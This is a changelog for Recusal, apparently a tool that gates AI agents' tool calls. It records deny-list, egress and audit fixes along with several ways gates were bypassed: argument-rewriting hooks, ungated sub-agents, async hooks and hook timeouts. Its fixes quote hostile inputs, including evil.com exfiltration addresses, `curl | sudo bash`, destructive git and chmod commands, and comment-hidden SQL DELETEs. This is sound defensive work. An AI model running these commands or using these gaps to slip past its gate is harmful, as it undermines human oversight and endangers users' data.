- `examples/README.md`: two new tables index every module that was missing from it, the eight
  cookbook recipe modules with what each refuses and the seven framework adapters with their
  pinned SDK versions, plus the `audit_sink.py` row. `tests/test_examples_readme_index.py` keeps
  the index and `examples/*.py` in sync, so an example can no longer ship unlisted. Contributed by
  @jdotc1 in #150. (#134)
- `docs/EXTENDING.md`: the `gate_tool_use` example now imports the function it calls, and the
  `compute_verdict` line is valid Python. A new test, `tests/test_documentation_examples.py`,
  parses every Python block in `docs/EXTENDING.md` and `docs/HOWTO.md` and checks that each
  `from recusal... import` names a real attribute, so a documentation example can no longer
  import something that does not exist. Contributed by @dannyward630 in #140. (#135)

## [0.12.5] - 2026-11-02

Two more agent runtimes are Tested: Google ADK and CrewAI, each with its own offline example,
pinned CI jobs and a weekly latest lane, each at the runtime's own hook. PATCH under
`STABILITY.md`: no public surface changes, and the gate behaves exactly as in 0.12.4. The
examples live under `examples/` and are not part of the installed package.

### Added
- `examples/crewai_gate.py`: gates CrewAI tool calls with CrewAI's own hooks.
  `install_recusal_hooks(policy)` registers a `before_tool_call` hook that judges each call
  with `decide` and blocks a refusal, and an `after_tool_call` hook that replaces CrewAI's
  fixed "Tool execution blocked by hook" line with Recusal's reason, so the model reads why;
  it returns the function that uninstalls both. The registry is process-global, so one
  install covers every agent, task and crew in the process; the tests pin that, the
  registration-order trap (a hook after the gate can change the argument dict it judged, so
  install the gate last), that another hook's block keeps CrewAI's own line, and that a hook
  exception is swallowed by CrewAI (the gate never relies on raising). Offline with a scripted
  `BaseLLM`, Python 3.10+, tested with exactly `crewai==1.15.34`, two new CI jobs and a weekly
  latest lane; CrewAI stays out of the package's dependencies. "Works with" marks CrewAI
  Tested. (#106)
- `examples/google_adk_gate.py`: gates Google ADK tool calls with the ADK's own
  `before_tool_callback`. `recusal_before_tool(policy)` judges each call immediately before
  the `LlmAgent` runs it and answers a refusal as the tool's response; `gated_agent(agent,
  policy)` returns a gated copy with the gate as the last callback and gates `sub_agents` and
  the agent behind every `AgentTool`, refusing a `code_executor` or an `LlmAgent` subclass;
  `RecusalPlugin(policy)` is the same gate as a runner plugin for every agent a runner
  drives. The tests show why the gate is last (a later callback can change the arguments it
  judged), that a gate on the parent alone misses a sub-agent reached by transfer, and that
  the plugin covers it. Offline with a scripted model, Python 3.11+ (the ADK's minimum),
  tested with exactly `google-adk==2.13.0` and `google-genai==2.34.0`, two new CI jobs and a
  weekly latest lane; the ADK stays out of the package's dependencies. "Works with" marks
  Google ADK Tested. (#105)

### Changed
- `docs/VERIFY.md` records the 0.12.3 and 0.12.4 verification runs.

## [0.12.4] - 2026-11-02

A hardening release. PATCH under `STABILITY.md`: no new public surface. Four enforcement
gaps found by an outside review and reproduced on main are closed, each with tests that
fail on 0.12.3: a malformed `Finding` folded as a pass, `in_range` passed the string
`"NaN"`, the MCP collector's request write had no deadline, and `doctor` passed a hook
registration that never gates (background, narrowed, disabled, or without
`"onFailure": "block"`). The copied policy examples and cookbook recipes now refuse what
they claimed to refuse. The kernel's byte pin moved for the first fix and nothing else;
`STABILITY.md` records why and what stays frozen. Existing installs: run
`python -m recusal doctor`, then `python -m recusal init --repair-launcher`.

### Fixed
- **A malformed `Finding` can no longer fold as a pass.** `Finding("x", "CRITICAL", False)`
  (a string severity), a Finding whose severity was set to an unknown level, and one whose
  `passed` was a string such as `"no"` all folded to PASS: `compute_verdict` compared the
  severity enum by identity and read the outcome by truthiness, so a failed CRITICAL
  finding went uncounted. `Finding` now validates at construction (severity normalized to
  the enum, `passed` must be a bool or exactly 0/1), the fold re-validates every instance
  it is handed, and a loose dict whose `passed` is an arbitrary object (a list, a dict,
  `None`, an instance) is refused in strict mode and reads as a failure in lenient mode,
  never as a pass. `decide` and the Claude Code hook deny on every one of these, proven in
  `tests/test_evidence_validation.py`. The kernel's byte pin in `tests/test_authorization.py`
  moved for this fix and nothing else; the fold rule for valid evidence is unchanged
  (`STABILITY.md`).
- **`in_range` counts the string `"NaN"` as a violation.** It converted to a float NaN whose
  comparisons are all false, so it passed every range; `"inf"` and `"-Infinity"` now count
  too. A float NaN in the data is still a null and still skipped, as documented; `null_rate`
  accounts for it.
- **The MCP collector's request writes are deadline-bounded.** A server that handed back a
  long `nextCursor` and then stopped reading its stdin held the collector past every
  deadline until it exited, because the pipe write had none (reproduced: a 2 s hang against
  a 0.4 s observation deadline on Windows, whose pipe buffer is 4 KiB). The write now runs
  under the remaining observation time and a stalled server is refused; `nextCursor` is
  capped at 2,000 characters. Two regression tests pin it.
- **`doctor` judges the registration, not just the launcher text.** It passed with
  `"async": true` (a background hook's verdict never gates the call), a matcher that names
  no tool, and `"disableAllHooks": true`. New checks: `hooks_enabled`, `hook_synchronous`
  and `hook_type` (CRITICAL), `hook_matcher_covers_every_tool` and `hook_blocks_on_failure`
  (ERROR, exit 1 "degraded"), and the hook `timeout` reported as a metric only, since a
  fast gate can legitimately run under a short one.
- **Generated hooks set `"onFailure": "block"`.** Without it Claude Code runs the tool call
  when the hook times out, cannot start, or exits with a code other than 0 or 2. `init`
  registers the field on both launchers and the plugin's `hooks.json` carries it; Claude
  Code 2.1.295 and later honor it, older versions block on `exit 2` only, and the README
  and HOWTO say so. Existing installs: `init` on an installed gate now says when the field
  is missing, `doctor` reports it, and `init --repair-launcher` adds it to a canonical
  launcher without touching a customized hook.
- **Copied policies refuse what they claimed to refuse.** The cookbook recipes and the
  example policies are the text users paste into their own gate, so a gap in them is a gap
  in the user's security boundary. Documentation, examples and tests only; the `recusal`
  package does not change.
  - `examples/scenarios.py` `data_exfiltration` read only the last `@`, so
    `a@evil.com,b@acme.com`, `a@evil.com;b@acme.com`, `Attacker <a@evil.com>, b@acme.com`
    and `x@evil.com@acme.com` all passed as `acme.com`. It now uses the recipe 5 parsing
    from `examples/egress_allowlist.py`: every recipient field (`to`, and `cc`, `bcc`,
    `reply_to` when present) must read as exactly one bare mailbox on an allowed domain,
    or the call is refused whole.
  - `examples/scenarios.py` `unscoped_sql` was a lowercase substring test, so
    `DELETE FROM users -- where id=1`, `DELETE FROM users /* where */`, `TRUNCATE users`,
    `DROP TABLE users` and `DELETE FROM t; DELETE FROM u WHERE 1` all passed. It now
    delegates to the tested recipe 2 scanner, `examples/sql_scope_policy.py`, which refuses
    each of them, and keeps its `Finding.ok("sql_scope")` on a scoped statement, so the
    cookbook's "proven form" sentence is true.
  - `docs/COOKBOOK.md` recipe 11, the hand-rolled allowlist, confined writes with
    `os.path.abspath`, so a symlink or junction inside `./workspace` pointing outside it
    passed as inside; the library it claims to equal resolves both sides with `realpath`.
    The block now does the same, and refuses `{"command": None}` and `{"file_path": 7}`
    instead of raising `TypeError`. `tests/test_cookbook_blocks.py` runs the printed block
    against a real junction (Windows) or symlink (POSIX), skipping with a named reason only
    where the host cannot create one.
  - `docs/COOKBOOK.md` recipe 12 and `examples/mcp_governance.py` matched a destructive
    verb only as the first `_`-separated word, case-sensitively, so
    `mcp__github__Delete_repo`, `mcp__github__DELETE_REPO`, `mcp__github__deleteRepository`,
    `mcp__github__repo_delete` and `mcp__github__force_delete_branch` all deferred, as did
    the empty action `mcp__github__`. Both now casefold the action, match a verb at any
    `_` or camelCase word boundary, and refuse a call that names no action
    (`mcp_unnamed_action`); the two stay identical and both are tested.
  - `docs/COOKBOOK.md` recipe 5 and `examples/egress_allowlist.py` inspected only `to`,
    so `send_email {"to": "a@example.com", "cc": "x@evil.com"}` (and the same with `bcc`
    or `reply_to`) deferred. Both now govern every recipient field present and say so;
    `tests/test_egress_example.py` and `tests/test_cookbook_egress.py` pin it.

## [0.12.3] - 2026-11-02

Two more surfaces are Tested: the LangGraph audit trail (every `ToolNode` call on the
hash-chained log, labeled `langgraph.toolnode`) and OpenAI function calls gated in an
application's own loop, Responses API and Chat Completions alike. PATCH under
`STABILITY.md`: no public surface changes, and the gate behaves exactly as in 0.12.2. The
examples live under `examples/` and are not part of the installed package; no new CI jobs,
the existing LangGraph and OpenAI Agents jobs run their tests.

### Added
- `examples/langgraph_audit.py`: the LangGraph audit trail. `recusal_audited_gate(policy,
  log)` and `recusal_audited_agate(policy, log)` are the `ToolNode` gates from
  `langgraph_gate.py` with the decision written to a hash-chained `AuditLog` entry labeled
  `langgraph.toolnode`, keyed by LangGraph's tool call id, holding a SHA-256 fingerprint of
  the arguments and never their text. The decision logic is the one function the plain gate
  uses, with the recording arguments passed through to `decide`, so the two cannot drift;
  the tests prove the same decision and the same `ToolMessage` across a corpus of policies
  and inputs, sync and async. An unwritable log or a failing sink refuses the call and no
  tool runs. `main()` records three calls, verifies the log with `recusal audit verify`,
  edits one entry and shows the verifier refusing it. "Works with" marks the LangGraph audit
  trail Tested; the two LangGraph CI jobs and the weekly lane run its tests. (#77)
- `examples/openai_responses_gate.py`: gate OpenAI function calls in the loop your own
  application runs, no framework. `gate_function_calls(response, tools, policy)` judges every
  `function_call` item of a Responses API result and returns one `function_call_output` per
  call under its own `call_id`; `gate_tool_calls(completion, tools, policy)` does the same for
  Chat Completions `tool_calls` with `role: "tool"` messages. One decision function serves
  both shapes: arguments are decoded as the tool would receive them, invalid JSON, non-object
  arguments, an unknown tool and a raising policy are refused and never run. Default-deny on
  what the adapter does not understand: any other output item or tool call type
  (`custom_tool_call`, hosted tool calls, a type a later SDK adds) raises, naming the type;
  a call without an id is refused, because on `openai==3.34.0` neither `FunctionCallOutput`
  nor `ChatCompletionToolMessageParam` requires one; and every call must be answered exactly
  once. The fixtures are real SDK objects built with `model_validate`, offline. "Works with"
  marks OpenAI Responses and Chat Completions Tested; the two OpenAI Agents CI jobs and the
  weekly lane run its tests. (#81)

### Changed
- `docs/VERIFY.md` records the 0.12.2 verification run.
- **ruff 0.17.1.** The dev pin and the pre-commit hook move together; nothing needed
  reformatting and no new lint fires. 0.17.2 and 0.17.3 are inside the seven-day
  cooldown. Lands Dependabot #125, which bumped only the dev pin.
- **Actions bumped.** `pypa/gh-action-pypi-publish` 1.14.3 and `ossf/scorecard-action` 2.5.0,
  each SHA checked against its tag. Lands Dependabot #123.

## [0.12.2] - 2026-10-17

Two more agent runtimes are Tested: LangChain `create_agent` and OpenAI Agents SDK function
tools, each with its own example, pinned CI jobs and a weekly latest lane. PATCH under
`STABILITY.md`: no public surface changes, and the gate behaves exactly as in 0.12.1. The
examples live under `examples/` and are not part of the installed package.

### Added
- `examples/langchain_agent_gate.py`: gates LangChain `create_agent` tool calls with the
  same `recusal_gate` as middleware, sync and async (`recusal_agate` for `ainvoke`), tested
  with `langchain==1.4.3` on top of the LangGraph pins. The gate must be listed last in
  `middleware=`: the tests show that an argument rewriter, a human-in-the-loop edit or
  `LLMToolEmulator` listed after it acts on a call the gate never saw, and that the same
  calls are refused when the gate is last. "Works with" marks LangChain `create_agent`
  Tested. Contributed by @soyeladice-svg in #75. (#72)
- `examples/openai_agents_gate.py`: gates OpenAI Agents SDK function tools with a Recusal
  tool input guardrail, tested with `openai-agents==0.24.0` and `openai==3.34.0` in two
  new CI jobs and the weekly latest lane, with a surface probe
  (`tests/test_compat_openai_agents.py`). `gated_agent(agent, policy)` refuses what the
  guardrail cannot see instead of skipping it: every tool type other than a function tool
  (default-deny, so a type added in a later SDK release is refused too), `mcp_servers`,
  handoffs, `Agent` subclasses such as `SandboxAgent`, the Codex tool, and an
  `agent.as_tool(...)` whose sub-agent is not itself gated. The tests show why the last
  one matters: a guardrail on the parent alone sees only the sub-agent's input, and the
  ungated sub-agent runs a `DELETE`. "Works with" marks OpenAI Agents SDK function tools
  Tested. (#78)

### Changed
- `claude-plugin/README.md`: the plugin folder has its own README, saying plainly that the
  hook denies tool calls, what the shipped deny list refuses, how to install it and its
  limits. Plugin directories read this folder, not the repository README.
  `tests/test_claude_plugin.py` keeps it at least 40 words, keeps that sentence, and keeps
  its install commands equal to the repository README's.
- README: the first screen says what Recusal does in two sentences, then shows the demo
  and the "Works with" table; the longer explanation follows them, unchanged.
  `docs/VERIFY.md` records the 0.12.1 verification run.

## [0.12.1] - 2026-10-13

The deny list refuses more git commands that lose work or history, and the launcher refuses
an empty `CLAUDE_PROJECT_DIR` before any interpreter starts. PATCH under `STABILITY.md`:
no public surface changes. Both fixes refuse calls that were allowed before; who is
affected is said in each entry. The examples live under `examples/` and are not part of
the installed package.

### Fixed
- **An empty `CLAUDE_PROJECT_DIR` is refused by name.** The launcher builds the gate path
  from `CLAUDE_PROJECT_DIR`, which has been reported empty in hook environments. Empty,
  the path collapsed to `/.claude/hooks/recusal_gate.py`: the root of the current drive
  under PowerShell, a folder any signed-in Windows user can create, and Git's install
  folder under Git Bash. The launcher ran a gate found there, or refused every call with
  "hook did not run cleanly" and no cause. Now it refuses before any interpreter starts:
  `recusal gate: CLAUDE_PROJECT_DIR is empty, so the gate script cannot be found; failing
  closed`. The plugin's launcher checks `CLAUDE_PLUGIN_ROOT` the same way, and the
  launchers in the README, `docs/HOWTO.md`, `docs/EXAMPLE.md` and the examples carry the
  same check. Who is affected: every install. Existing installs keep working as before;
  `recusal doctor` names a launcher from 0.10.1 through 0.12.0 as outdated, and
  `recusal init --repair-launcher` replaces it, touching nothing else.
- **The deny list refuses more git commands that throw away working-tree changes.** It
  already refused `git clean -f`, `git checkout --`, `git restore` and `git reset --hard`;
  it now also refuses `git checkout -f` / `--force`, `git checkout .` and `./path`,
  `git switch -f` / `--force` / `--discard-changes`, `git worktree remove --force`, and
  `git stash drop` / `clear`. Global options before the subcommand no longer hide it:
  `git -C repo clean -fd`, `git -c k=v checkout -- .` and `git --work-tree=. restore x`
  were allowed and are now refused. Safe neighbours still defer (`git checkout main`,
  `git switch -c topic`, `git worktree remove` without `--force`, which git itself refuses
  for a dirty worktree, `git stash list` / `pop`). Who is affected: deny-list users whose
  agent runs one of these; each is refused with `refusing destructive command`. Not
  covered: `git checkout <file>`, which a deny list cannot tell apart from
  `git checkout <branch>`.
- **The deny list refuses git commands that delete branches, tags, remote refs or the
  history that recovers them.** Now refused: `git branch -D`, `-d -f` / `--delete
  --force`, and `-M` / `-C` (which rename or copy over an existing branch); `git tag -d`;
  `git push --delete` / `-d`, a `:ref` refspec (`git push origin :old`), `--mirror` and
  `--prune`; `git reflog expire` / `delete`; `git gc --prune=now` / `all`; `git prune`;
  `git update-ref -d`. Global options before the subcommand don't hide them. What git
  itself protects still defers: `git branch -d` (git refuses an unmerged branch), `-m`,
  `-c` and `-f`, `git push origin HEAD:main` and a bare `:`, `git fetch --prune`,
  `git remote prune`, `git worktree prune`, `git reflog show` and plain `git gc`. Git reads
  `-d` and `-D` differently, so the branch check reads the command in its original case;
  `git` and `branch` match in any case. Who is affected: deny-list users whose agent runs
  one of these; each is refused with `refusing destructive command (git history loss)`.
- **`examples/agent_loop.py` refuses a `DELETE` whose `WHERE` is only in a comment.**
  Its SQL check looked for the word `where` anywhere, so
  `DELETE FROM users -- where id = 1` was allowed. It now uses the tested SQL scope
  policy, which strips comments and quotes first (#79, thanks @jay23606).

### Changed
- README "Works with": a new **Wanted** status marks an open issue nobody has taken yet,
  and **Coming** now means work has started. The four unclaimed issues (#77, #78, #80,
  #81) move to Wanted, and five new rows invite help with Google ADK (#105), CrewAI
  (#106), Pydantic AI (#107), MCP tools in the OpenAI Agents SDK (#108) and LlamaIndex
  (#109). `tests/test_works_with.py` requires every Wanted row to link an issue.
- CI: the commit credit check is now a heads-up on pull requests and never blocks one.
  It points out a commit that would list an AI tool or a bot as a GitHub contributor
  (any address at Anthropic, OpenAI, xAI or Cursor, the GitHub accounts of AI coding
  agents, or any `[bot]` account), and the maintainer removes that line when merging,
  keeping the contributor as the author. Main is still checked strictly. Renamed from
  `No Anthropic co-author trailer` to `Contributor credit`; `CONTRIBUTING.md` says
  AI-assisted contributions are welcome and there is nothing the contributor needs to do.

### CI
- **Every code block in the cookbook runs.** `tests/test_cookbook_blocks.py` executes each
  Python block in `docs/COOKBOOK.md` as printed and checks the verdicts recipes 1 to 6, 8
  and 9 promise, so a recipe can no longer drift from the code (#59, thanks @jum-apzn).
- **Recipe 14 runs with the real MCP SDK.** The SDK is not a Recusal dependency, so the
  main test job skips that recipe. A new job, `Cookbook with the MCP SDK (Python 3.12)`,
  installs `mcp==2.3.0` on every pull request, and `compat.yml` installs the newest SDK
  each week; in both, a skipped recipe 14 fails the job. With the older 1.x SDK installed,
  the test now skips with a reason instead of failing.
- **Dependabot keeps the pins current.** `.github/dependabot.yml` opens weekly pull
  requests for the SHA-pinned GitHub Actions and the Python tooling (the hash-locked
  release environment and the dev tools), proposing a release only once it is 7 days old.
  Recusal itself still has no runtime dependencies.
- **Workflow actions updated.** Every SHA pin was checked against its upstream tag:
  `actions/checkout` 7.0.1, `actions/setup-python` 7.0.0, `actions/upload-artifact` 7.0.1,
  `actions/download-artifact` 8.0.1 (a digest mismatch on download now fails the release
  job instead of warning), `actions/attest-build-provenance` 4.2.2, `anchore/sbom-action`
  0.24.3, `sigstore/gh-action-sigstore-python` 3.5.0 and `pypa/gh-action-pypi-publish`
  1.14.2.
- **ruff 0.16.10.** The dev pin and the pre-commit hook move together; nothing needed
  reformatting. `tests/test_precommit_pins.py` fails if the hook's ruff differs from the
  dev pin or its mypy leaves the 1.x line the dev extras allow.
- **Release toolchain relocked.** `release-requirements.txt` moves to build 1.6.1 and
  twine 7.0.0 with 13 updated dependencies, every pin carrying the sha256 of each file
  PyPI serves for it. hatchling stays on 1.27.0 and mypy on 1.x while Python 3.9 is
  supported, and `.github/dependabot.yml` no longer proposes either past that line.

## [0.12.0] - 2026-10-10

Any runtime that calls `decide` can now write the same audit record the Claude Code hook
writes, and two defects in the gate itself are fixed. MINOR under `STABILITY.md`: `decide`
gains optional keyword-only parameters, and without them it is unchanged. The fixes change
behavior only where the old behavior was wrong; who is affected is said in each entry. The
examples live under `examples/` and are not part of the installed package.

### Added
- **`decide(audit=...)`.** `recusal.claude_code.decide` accepts an optional `AuditLog`, so
  LangGraph, the OpenAI Agents SDK or a hand-written loop gets the same tamper-evident,
  hash-chained record as the hook:
  `decide(tool_name, tool_input, policy, audit=log, surface="my_runtime.tool_gate", tool_use_id=call_id)`.
  `surface` is required whenever `audit=` is passed and names the runtime that
  adjudicated; there is no default, so an entry cannot claim a runtime it did not come
  from, and `claude_code.pretooluse` is reserved for the hook. Passing a recording
  argument without `audit=` raises, rather than silently recording nothing. The hook and
  `decide` now write through one shared recorder, with the same keys, the same chain and
  the same fail-closed rule when the log cannot be written. (#76)
- `recusal_agate(policy)` in `examples/langgraph_gate.py`: the LangGraph gate for
  `awrap_tool_call`, so async agents run through `ainvoke` are gated the same way as sync
  ones. Refusals and policy errors are handled by the same code in both paths, and a
  policy that raises still denies. Contributed by @Sinkleberg in #74. (#73)
- `examples/composed_policies.py` (cookbook recipe 10): composes the destructive-shell,
  workspace-write and egress policies into one gate, with tests that pin CRITICAL
  precedence, order independence and error-to-deny. Contributed by @soyeladice-svg in
  #69. (#58)
- `examples/quality_gate.py` (cookbook recipe 8): refuses unusable quality evidence. A
  `NaN`, infinite or out-of-range coverage figure, or a negative, non-integer or `bool`
  failed-test count, is now a named error instead of a pass or an exception.
  Contributed by @soyeladice-svg in #70. (#55)
- `examples/subject_guard.py` (cookbook recipe 4): refuses a write to a customer record
  when the session has no subject, or the target does not match it. Contributed by
  @soyeladice-svg in #71. (#56)

### Fixed
- **`allowlist_policy(allow=...)` was skipped for Read, Grep and Glob.** The built-in
  read-only defaults were checked before the `allow=` predicates, so
  `allow={"Read": lambda args: False}` still let every `Read` through and the predicate
  never ran. The docstring always said the predicate is the whole decision for its tool;
  it now is. Affects only policies that pass `allow=` for one of those three tools; every
  other policy decides exactly as before. Found by an outside review. (#82)
- **The audit fingerprint folded different inputs together.** The input fingerprint used
  `json.dumps(..., default=str)`, so `{1: "x"}` and `{"1": "x"}` shared a fingerprint, an
  object shared one with its `str()`, and `NaN` was recorded as if it were JSON. It now
  uses the strict serializer `recusal.authorization` already uses. Every valid JSON input
  hashes exactly as before (0 differences across 50,000 random inputs), so existing logs
  keep their meaning. An input outside JSON is denied when it would be recorded, or keeps
  its decision with no fingerprint under `fail_closed=False`. The hook now fingerprints
  only when it has a log, so no unaudited decision changes. Found by an outside review.
  (#82)
- **Windows: concurrent first appends to a new audit log could raise.** Two processes
  making their first append at the same instant both tried to write the lock file's
  one-time first byte, and Windows refused the second with `PermissionError`. The second
  writer now waits its turn through the existing lock retry, which still fails closed on
  a real permission problem. Linux and macOS are unaffected. Contributed by @biggdawg320
  in #68. (#67)
- `examples/scenarios.py`: the wrong-subject scenario no longer treats an unset session
  subject and an unset target as a match. Contributed by @soyeladice-svg in #71. (#56)

### Changed
- `CONTRIBUTING.md` and CI: a commit that names an Anthropic address as co-author,
  author or committer is refused by a required check, because GitHub lists such an
  address as a repository contributor. AI-assisted contributions are welcome; only the
  trailer is refused, and `python tools/check_trailers.py origin/main..HEAD` checks a
  branch before it is pushed. (#83)

## [0.11.1] - 2026-10-02

One fix in `recusal.checks`, and the first adapter example for an agent framework other
than Claude. PATCH under `STABILITY.md`: valid thresholds give exactly the verdicts they
gave before; only an unusable threshold now fails loudly instead of passing. The example
lives under `examples/` and is not part of the installed package.

### Fixed
- **A `NaN` or out-of-range threshold silently turned a data check off.** `row_count`,
  `null_rate` and `in_range` did not validate their thresholds, and a `NaN` makes every
  comparison false, so `null_rate(rows, "a", max_rate=float("nan"))` passed no matter how
  many values were empty. A threshold that is `NaN`, infinite, a `bool`, or outside its
  meaning (`max_rate` outside 0 to 1, a negative `min_rows`, `in_range` with
  `min_value > max_value`) is now reported as a failing finding that says "invalid
  threshold", the way `date_range` already reports an invalid window. Contributed by
  @RugvedBane in #63. (#57)

### Added
- `examples/langgraph_gate.py`: gates a LangGraph agent's tool calls with Recusal.
  A user's own `@tool` functions go unchanged into LangGraph's prebuilt `ToolNode`, and
  `recusal_gate(policy)` is attached with `wrap_tool_call`, so every proposed call is
  adjudicated before it runs and a refusal comes back to the agent as an error
  `ToolMessage` carrying the reason. Offline and deterministic (no model or API key),
  Python 3.10+, tested with exactly `langgraph==1.2.12` and `langchain-core==1.6.5`,
  with two new CI jobs, and LangGraph stays out of the package's dependencies.
  Contributed by @soyeladice-svg in #62. (#60)

### Changed
- The README and package description now say what Recusal already was: framework-neutral,
  for Claude Code, MCP, LangGraph, or any agent loop, with a short note on what the
  LangGraph gate guards and what it doesn't. (#64)

## [0.11.0] - 2026-09-27

One new check and a set of tested cookbook examples, all from the project's first two
outside contributors. MINOR under `STABILITY.md`: `recusal.checks.date_range` is added;
nothing that existed changes. The examples live under `examples/` and are not part of the
installed package.

### Added
- `recusal.checks.date_range`: fail when any date or datetime in a column falls outside
  an inclusive window. Strings are parsed against one explicit grammar, so every supported
  Python gives the same verdict, and an invalid window (unparseable, mixed kinds, or
  inverted) is reported as a caller error rather than as row violations. Contributed by
  @DYNOSuprovo in #17, the project's first outside contribution.
- Seven runnable, tested examples, and a hardened eighth, each linked from the guide it
  completes. None changes the `recusal` package. Contributed by @fatihcvs in #23, #24,
  #25, #33, #34, #38, #39, #48, #49, #50 and #51.
  - `examples/audit_sink.py`: a custom `AuditSink` that mirrors each entry to a local
    file and advances its head only after a successful write, so a failed delivery is
    never recorded as delivered.
  - `examples/egress_allowlist.py` (cookbook recipe 5): checks literal email and HTTP(S)
    destinations against an explicit domain set, refuses missing or malformed ones, and
    states what it cannot see, such as addresses built inside a shell command.
  - `examples/action_budget.py` (cookbook recipe 7): a SQLite counter that keeps the
    count across fresh hook processes and does not lose increments under concurrent
    hooks.
  - `examples/workspace_policy.py` (cookbook recipe 3): confines explicit writes to a
    workspace root after resolving symlinks, so a link inside the workspace can no
    longer point a write outside it, and refuses secret-looking paths below the
    workspace root, so a project folder such as `credentials-api` is not refused.
  - `examples/sql_scope_policy.py` (cookbook recipe 2): a lexical scanner that ignores
    comments and quoted text, checks each statement on its own, and refuses a
    `DELETE`/`UPDATE` with no top-level `WHERE`, so `updated_at` is no longer mistaken
    for a command and a commented-out `WHERE` no longer counts. An unquoted `#` is
    refused, because it starts a comment in MySQL and MariaDB. A `DELETE` or `UPDATE`
    inside a `WITH` clause needs its own `WHERE`; a sibling query cannot supply it.
  - `examples/destructive_shell_policy.py` (cookbook recipe 1): wraps Recusal's own
    reference deny list, with optional local markers on top, so the recipe cannot
    fall behind the engine it teaches.
  - `examples/approved_tool_policy.py` (cookbook recipe 9): an allowlist that refuses a
    missing, empty, non-string or unknown tool name.
  - `examples/injection_quarantine.py` (cookbook recipe 6, hardened): normalizes case,
    spacing and invisible characters before matching, and says plainly that phrase
    matching is a tripwire, not a defense.

### Fixed
- **Cookbook recipe 5 (egress allowlist) could let data go to the wrong address.** The
  copy-paste text read only the last `@` of an email `to`, so `a@evil.com,b@acme.com`
  passed as `acme.com`, and a missing or unreadable destination was allowed. Both the
  text and `examples/egress_allowlist.py` also trusted `https://evil.com\@acme.com/`,
  which Python's `urlparse` reads as `acme.com` and a browser-style parser as
  `evil.com`. Both now refuse lists, missing destinations, backslashes and userinfo, and
  a new test runs the cookbook text exactly as printed so it cannot drift from the
  tested example again. Documentation and examples only; the `recusal` package does not
  change. (#28)

## [0.10.3] - 2026-09-25

One deny-list fix. PATCH under `STABILITY.md`: the reference deny list now refuses two
command shapes it should have refused already; nothing it refused before is allowed now.

### Fixed
- **A pipe into an interpreter behind a wrapper or a path was not refused.** The
  pipe-into-interpreter check matched only a bare interpreter name right after the pipe,
  so `curl … | bash` was refused but `curl … | sudo bash`, `| sudo -E sh`, `| env bash`,
  `| /usr/bin/env bash`, `| doas sh`, `| nohup sh`, `| timeout 60 bash` and
  `| /bin/bash` were allowed. A second check now refuses an interpreter behind one of
  those wrappers or a path. The interpreter must be a whole word, so `| grep bash` and
  `| sudo tee /etc/bash.bashrc` still defer.
- **Recursive `chmod` to a world-writable mode was refused in only one spelling.**
  `chmod -R 777` was refused, but `chmod 777 -R`, `chmod -R a+rwx`, `chmod -R o+w` and
  `chmod -R u+x,o+w` were not. The flag and the mode are now matched in either order,
  including the symbolic modes that grant write to everyone; removing write
  (`chmod -R o-w`) still defers.

Found while turning cookbook recipe 1 into a contributor issue: the recipe was checked
against the package's own deny list, and the package missed these too. 17 new red-team
cases fail on 0.10.2 and pass here, alongside new cases that must keep deferring.

## [0.10.2] - 2026-09-23

One determinism fix, found while reviewing a contribution. PATCH under `STABILITY.md`: on
Python 3.9 nothing changes; on 3.11+ the expiry check now refuses the timestamp formats
only those versions accepted, so every supported Python gives the same verdict.

### Fixed
- **The authorization expiry check gave different verdicts on different Pythons.** It
  parsed `expires_at` and `now` with `datetime.fromisoformat`, which accepts far more
  from Python 3.11 on, so `2026-12-31T23:59:59.5Z`, `20261231T235959Z`, a 9-digit
  fraction, or an ISO week date was accepted on 3.12 and refused on 3.9: the same
  authorization evidence, two verdicts. The check now parses one explicit grammar on
  every version: `YYYY-MM-DD`, `T` or a space, `HH:MM` with optional `:SS` and a 3 or
  6 digit fraction, then `Z` or `±HH:MM`. That is exactly the set 3.9 accepted (measured:
  the old and new parsers agree on every listed input on 3.9, parsed values included),
  so nothing changes on 3.9 and 3.11+ now refuses the formats only it accepted.
  Present since 0.9.0; found while reviewing a contribution that used the same parser.

### Added
- `tests/test_cross_version_determinism.py`: CI fails if `recusal/` calls a
  version-dependent parser (`fromisoformat`), and `CONTRIBUTING.md` states the rule: the
  same evidence gives the same verdict on every supported Python.

## [0.10.1] - 2026-09-23

Two first-run fixes found by installing 0.10.0 from PyPI into a fresh virtual
environment and using it as a new adopter would. PATCH under `STABILITY.md`: the
kernel, manifest schema v8, hook semantics, CLI shapes and exit codes are unchanged.

### Fixed
- **The launcher `init` registers now skips an interpreter that cannot import recusal.**
  It used to run the first `python3` / `python` / `py` that was 3.9 or newer, so with
  recusal installed in a virtual environment behind a system Python, the gate refused
  every tool call (fail-closed, but unusable). The probe is now
  `import sys; sys.version_info >= (3, 9) or sys.exit(1); import recusal`, in the POSIX
  and PowerShell launchers and in every manual-registration example; with no candidate
  that can import recusal it still fails closed, and says so. The plugin launcher is
  unchanged: it vendors its runtime and needs only a Python.
- `recusal init --repair-launcher` recognizes the launchers 0.10.0 and earlier
  registered and upgrades them in place, leaving other hooks untouched; `recusal doctor`
  names an outdated launcher as a warning. Upgrade an existing project with
  `recusal init --repair-launcher`.

### Changed
- **The pin-time size screen is recalibrated from 4,000 to 8,000 characters**
  (`MAX_DECLARED_CHARS`, the default `max_chars` of `screen_tool_declarations` and
  `screen_server_instructions`). Measured with this package's own screen over 10 widely
  used servers (103 tools), the largest legitimate declarations were 4,470 (Notion) and
  4,090 (sequential-thinking) characters and everything else 2,880 or less, so the old
  cap flagged ordinary tools and taught reflexive `--force`. 8,000 clears every measured
  tool and still flags a declaration of several pages; the marker screen and the depth
  cap are unchanged, and a caller can still pass `max_chars=4000`.

## [0.10.0] - 2026-09-23

Alignment release: the MCP 2026-07-28 revision, current Claude Code behavior, and the
release lock. The kernel, manifest schema v8, and every CLI shape and exit code are
unchanged; a manifest pinned by 0.9.0 verifies unchanged (checked against a live MCP
Python SDK 2.2 server), so this is a MINOR release under `STABILITY.md`.

### Added
- **MCP 2026-07-28 on stdio.** The collector opens with `initialize`, as Claude Code
  does for stdio servers by default, so a server that speaks both revisions is pinned
  through the same handshake Claude loads it through and cannot show the verifier a
  different catalog than the agent; a legacy server receives exactly the exchange 0.9.0
  sent. Only a server that rejects the handshake is observed the 2026-07-28 way: an
  `UnsupportedProtocolVersionError` naming this client's version, or any other error
  followed by a `DiscoverResult` from `server/discover`, leads to the stateless exchange
  (per-request `_meta` carrying the protocol version, client info and capabilities); a
  modern server that does not list 2026-07-28 refuses and is never downgraded. Modern
  results must carry `resultType: "complete"`; an `input_required` result is not an
  observation. Server instructions come from the discovery result, the same field and
